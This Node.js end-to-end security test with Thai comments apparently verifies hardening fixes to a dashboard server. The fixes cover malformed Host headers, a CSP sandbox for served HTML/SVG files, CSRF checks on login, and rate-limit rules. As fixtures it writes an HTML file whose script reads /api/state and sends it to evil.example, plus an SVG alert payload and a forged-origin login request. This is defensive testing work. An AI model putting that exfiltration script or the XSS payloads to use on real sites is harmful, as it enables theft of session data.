// e2e-security.mjs — เซิร์ฟเวอร์จริงโหมด sim (พอร์ตชั่วคราว): จุดที่แก้จากผลตรวจความปลอดภัย
//   1) request-target/Host ผิดรูป (//[x, Host: [) → 4xx และเซิร์ฟเวอร์ยังอยู่ (เดิม: unhandled rejection ปิดโปรเซสก่อนตรวจสิทธิ์)
//   2) ไฟล์ผลงาน .html/.svg เสิร์ฟพร้อม CSP sandbox · .md ไม่มี
//   3) ฟอร์ม /login จากเว็บอื่น (Origin ไม่ตรง) → 403 และไม่ถูกนับเป็นการเดาผิด
//   4) IP ถูกพัก: โทเคน API_TOKENS และคุกกี้เซสชันยังใช้ได้ · รหัสผ่าน/DASHBOARD_TOKEN ยังถูกพัก
//   GROCK_TEST_ROOT=<โฟลเดอร์ซอร์สอื่น> ใช้รันเทสต์นี้กับโค้ดรุ่นก่อนแก้ (พิสูจน์ว่าเทสต์จับปัญหาได้จริง)
import { spawn } from "node:child_process";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import net from "node:net";
import { fileURLToPath } from "node:url";

const ROOT = process.env.GROCK_TEST_ROOT || path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..", "..");
const freePort = (start) => new Promise((resolve) => { const tryPort = (p) => { const s = net.createServer(); s.once("error", () => tryPort(p + 1)); s.listen(p, "127.0.0.1", () => s.close(() => resolve(p))); }; tryPort(start); });
const PORT = await freePort(3881);
const BASE = `http://127.0.0.1:${PORT}`;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), "grock-e2e-security-"));
const DATA = path.join(TMP, "data");
const BOT = "bot-token-e2e-security-0123456789";
const ADMIN = "admin-token-e2e-security-0123456789";
const PASSWORD = "correct horse battery staple";
const env = { ...process.env, PORT: String(PORT), MODE: "sim", LOG_EVENTS: "0", GROCK_DATA_DIR: DATA, STATE_DB: "0", IMAGE_PROVIDER: "none",
  API_TOKENS: `bot:${BOT}:jobs`, DASHBOARD_TOKEN: ADMIN, DASHBOARD_PASSWORD: PASSWORD, LOGIN_MAX_FAILS: "2" };
for (const k of ["AUTH", "AUTH_PASSWORD", "AUTH_USER", "ALLOWED_HOSTS", "HOST", "ANTHROPIC_API_KEY", "STORAGE_PROVIDER", "JOB_WEBHOOK_URL", "WEBHOOK_ALLOWED_HOSTS", "TRUST_PROXY", "MAX_USD_PER_JOB", "TOKEN_DAILY_USD"]) delete env[k];
const child = spawn(process.execPath, ["server/index.js"], { cwd: ROOT, env, stdio: ["ignore", "pipe", "pipe"] });
let stderr = "", exited = null;
child.stderr.on("data", (c) => (stderr += c));
child.stdout.on("data", () => {});
child.on("exit", (code) => (exited = code));
const bearer = (t) => ({ authorization: `Bearer ${t}` });
const req = (p, init = {}) => fetch(`${BASE}${p}`, { redirect: "manual", ...init });
/** ส่งคำขอดิบผ่าน TCP (fetch สร้าง URL/Host ผิดรูปไม่ได้) → บรรทัดสถานะ หรือ "" เมื่อการเชื่อมต่อถูกตัด */
const raw = (text) => new Promise((resolve) => {
  const s = net.connect(PORT, "127.0.0.1", () => s.write(text));
  let buf = ""; s.setTimeout(3000, () => { s.destroy(); resolve(buf.split("\r\n")[0]); });
  s.on("data", (d) => (buf += d)); s.on("end", () => resolve(buf.split("\r\n")[0])); s.on("error", () => resolve(buf.split("\r\n")[0]));
});
const form = (body, origin, ip) => req("/login", { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded", ...(origin ? { origin } : {}), ...(ip ? { "x-forwarded-for": ip } : {}) }, body });

// แต่ละหัวข้อใช้ IP จำลองของตัวเอง (X-Forwarded-For จาก loopback = proxy ที่เชื่อได้) → ตัวจำกัดการเดาแยกกัน ไม่ปนข้ามหัวข้อ
// E2E_SECURITY_ONLY=2,3,4 เลือกหัวข้อ · E2E_SECURITY_REPORT_ALL=1 รันต่อเมื่อหัวข้อล้ม แล้วสรุปท้าย (ใช้กับ GROCK_TEST_ROOT ของโค้ดรุ่นเก่า)
const ONLY = (process.env.E2E_SECURITY_ONLY || "").split(",").map((s) => s.trim()).filter(Boolean);
const REPORT_ALL = process.env.E2E_SECURITY_REPORT_ALL === "1";
const failures = [];
const section = async (n, fn) => {
  if (ONLY.length && !ONLY.includes(String(n))) return;
  try { await fn(); } catch (err) { if (!REPORT_ALL) throw err; failures.push(n); console.log(`❌ หัวข้อ ${n}: ${String(err.message).split("\n")[0]}`); }
};
const as = (ip, h = {}) => ({ ...h, "x-forwarded-for": ip });

try {
  for (let i = 0; i < 80; i++) { try { if ((await req("/api/health", { headers: bearer(BOT) })).ok) break; } catch {} await sleep(250); }
  assert.equal((await req("/api/health", { headers: bearer(BOT) })).status, 200, "เซิร์ฟเวอร์พร้อม: " + stderr);

  await section(1, async () => { // ---------- 1) URL/Host ผิดรูปก่อนตรวจสิทธิ์ ----------
  const r1 = await raw(`GET //[x HTTP/1.1\r\nHost: 127.0.0.1:${PORT}\r\nConnection: close\r\n\r\n`);
  const r2 = await raw(`GET /api/health HTTP/1.1\r\nHost: [\r\nConnection: close\r\n\r\n`);
  await sleep(300);
  assert.equal(exited, null, `เซิร์ฟเวอร์ต้องไม่ล่ม (exit ${exited}) ${stderr.slice(-300)}`);
  assert.match(r1, /^HTTP\/1\.1 400 /, "request-target //[x → 400: " + r1);
  assert.match(r2, /^HTTP\/1\.1 403 /, "Host: [ → 403 จากการตรวจ Host ซึ่งทำก่อนล็อกอินทุก path (URL ใช้ฐานคงที่ จึงไม่ล่ม): " + r2);
  assert.equal((await req("/api/health", { headers: bearer(BOT) })).status, 200, "ยังตอบคำขอปกติได้");
  console.log("✅ request-target //[x → 400 และ Host: [ → 4xx โดยไม่ต้องล็อกอิน และเซิร์ฟเวอร์ยังทำงาน");
  });

  await section(2, async () => { // ---------- 2) ไฟล์ผลงาน HTML/SVG → CSP sandbox ----------
  await req("/api/settings", { method: "POST", headers: { ...bearer(ADMIN), "content-type": "application/json" }, body: JSON.stringify({ speed: 6 }) });
  const sub = await req("/api/jobs", { method: "POST", headers: { ...bearer(BOT), "content-type": "application/json" }, body: JSON.stringify({ goal: "สรุปข้อดีของการออกกำลังกายตอนเช้า 3 ข้อ" }) });
  assert.equal(sub.status, 202, "ส่งโจทย์ด้วยโทเคน jobs");
  const jobId = (await sub.json()).job.id;
  let job = null;
  for (let i = 0; i < 600 && !["done", "failed"].includes(job?.status); i++) { await sleep(300); job = (await (await req(`/api/jobs/${jobId}`, { headers: bearer(BOT) })).json()).job; }
  assert.equal(job.status, "done", "โจทย์จำลองเสร็จ");
  const out = path.join(DATA, "out", jobId); // โฟลเดอร์ผลงานของโจทย์ที่ไม่ผูกโปรเจกต์ (สร้างเมื่อมีไฟล์ — ที่นี่เขียนเองแทนผู้เขียนภายนอก เช่น MCP)
  fs.mkdirSync(out, { recursive: true });
  fs.writeFileSync(path.join(out, "notes.md"), "# notes\n");
  fs.writeFileSync(path.join(out, "page.html"), "<!doctype html><script>fetch('/api/state').then(r=>r.text()).then(t=>new Image().src='https://evil.example/?'+t)</script>");
  fs.writeFileSync(path.join(out, "pic.svg"), '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>');
  for (const name of ["page.html", "pic.svg"]) {
    const r = await req(`/api/jobs/${jobId}/files/${name}`, { headers: bearer(BOT) });
    assert.equal(r.status, 200);
    const csp = r.headers.get("content-security-policy") || "";
    assert.match(csp, /^sandbox\b/, `${name} ต้องมี CSP sandbox: "${csp}"`);
    assert.ok(!csp.includes("allow-same-origin"), `${name}: ห้าม allow-same-origin`);
    assert.equal(r.headers.get("x-content-type-options"), "nosniff");
  }
  const md = await req(`/api/jobs/${jobId}/files/notes.md`, { headers: bearer(BOT) });
  assert.equal(md.status, 200); assert.equal(md.headers.get("content-security-policy"), null, "ไฟล์ .md ไม่ต้องมี CSP");
  console.log("✅ ไฟล์ผลงาน page.html / pic.svg เสิร์ฟพร้อม CSP sandbox (สคริปต์ในไฟล์อ่าน API ของแดชบอร์ดไม่ได้), .md ปกติ");
  });

  await section(3, async () => { // ---------- 3) login CSRF ----------
  const ip = "198.51.100.3";
  for (let i = 0; i < 4; i++) {
    const r = await form("password=wrong-guess", "https://evil.example", ip);
    assert.equal(r.status, 403, `ฟอร์มจากเว็บอื่น → 403 (ครั้งที่ ${i + 1} ได้ ${r.status})`);
  }
  assert.equal((await form("password=wrong-guess", "null", ip)).status, 403, "Origin null → 403");
  const ok = await form(`password=${encodeURIComponent(PASSWORD)}`, BASE, ip);
  assert.equal(ok.status, 303, "รหัสถูกจากหน้าเว็บนี้ยังล็อกอินได้ (การยิงจากเว็บอื่นไม่ถูกนับ → ไม่ถูกพัก)");
  assert.match((ok.headers.get("set-cookie") || "").split(";")[0], /^grock_session=/);
  console.log("✅ /login จากเว็บอื่น (Origin ไม่ตรง/null) → 403 และไม่นับเป็นการเดาผิด, ล็อกอินจริงยังผ่าน");
  });

  await section(4, async () => { // ---------- 4) IP ถูกพัก: โทเคนเครื่อง/คุกกี้ใช้ได้ รหัสผ่านไม่ได้ ----------
  const ip = "198.51.100.4";
  const login = await form(`password=${encodeURIComponent(PASSWORD)}`, BASE, ip); // ล็อกอินไว้ก่อนถูกพัก
  const cookie = (login.headers.get("set-cookie") || "").split(";")[0];
  for (let i = 0; i < 2; i++) assert.equal((await form("password=wrong-guess", BASE, ip)).status, 401);
  const blocked = await form(`password=${encodeURIComponent(PASSWORD)}`, BASE, ip);
  assert.equal(blocked.status, 429, "เดาผิดครบ → รหัสผ่านถูกต้องก็ยังถูกพัก (กันเดาแบบขนาน)");
  assert.equal((await req("/api/health", { headers: as(ip, bearer(ADMIN)) })).status, 429, "DASHBOARD_TOKEN (ความลับของล็อกอิน) ถูกพักด้วย");
  assert.equal((await req("/api/health", { headers: as(ip, { authorization: "Basic " + Buffer.from("x:y").toString("base64") }) })).status, 429);
  assert.equal((await req("/api/health", { headers: as(ip, bearer("wrong-token")) })).status, 429, "โทเคนผิดระหว่างถูกพัก → 429");
  assert.equal((await req("/api/health", { headers: as(ip, bearer(BOT)) })).status, 200, "โทเคน API_TOKENS (Hermes/บอท) ยังใช้ได้ระหว่าง IP ถูกพัก");
  assert.equal((await req("/api/state", { headers: as(ip, { cookie }) })).status, 200, "คุกกี้เซสชันที่ล็อกอินไว้แล้วยังใช้ได้");
  console.log("✅ IP ถูกพัก: โทเคน API_TOKENS + คุกกี้เซสชันยังใช้ได้, รหัสผ่าน/DASHBOARD_TOKEN/Basic/โทเคนผิด → 429");
  });

  if (failures.length) { console.log(`\nหัวข้อที่ล้ม: ${failures.join(", ")}`); process.exitCode = 1; }
  else console.log("\nผ่านทั้งหมด");
} finally {
  child.kill();
  await sleep(300);
  fs.rmSync(TMP, { recursive: true, force: true });
}
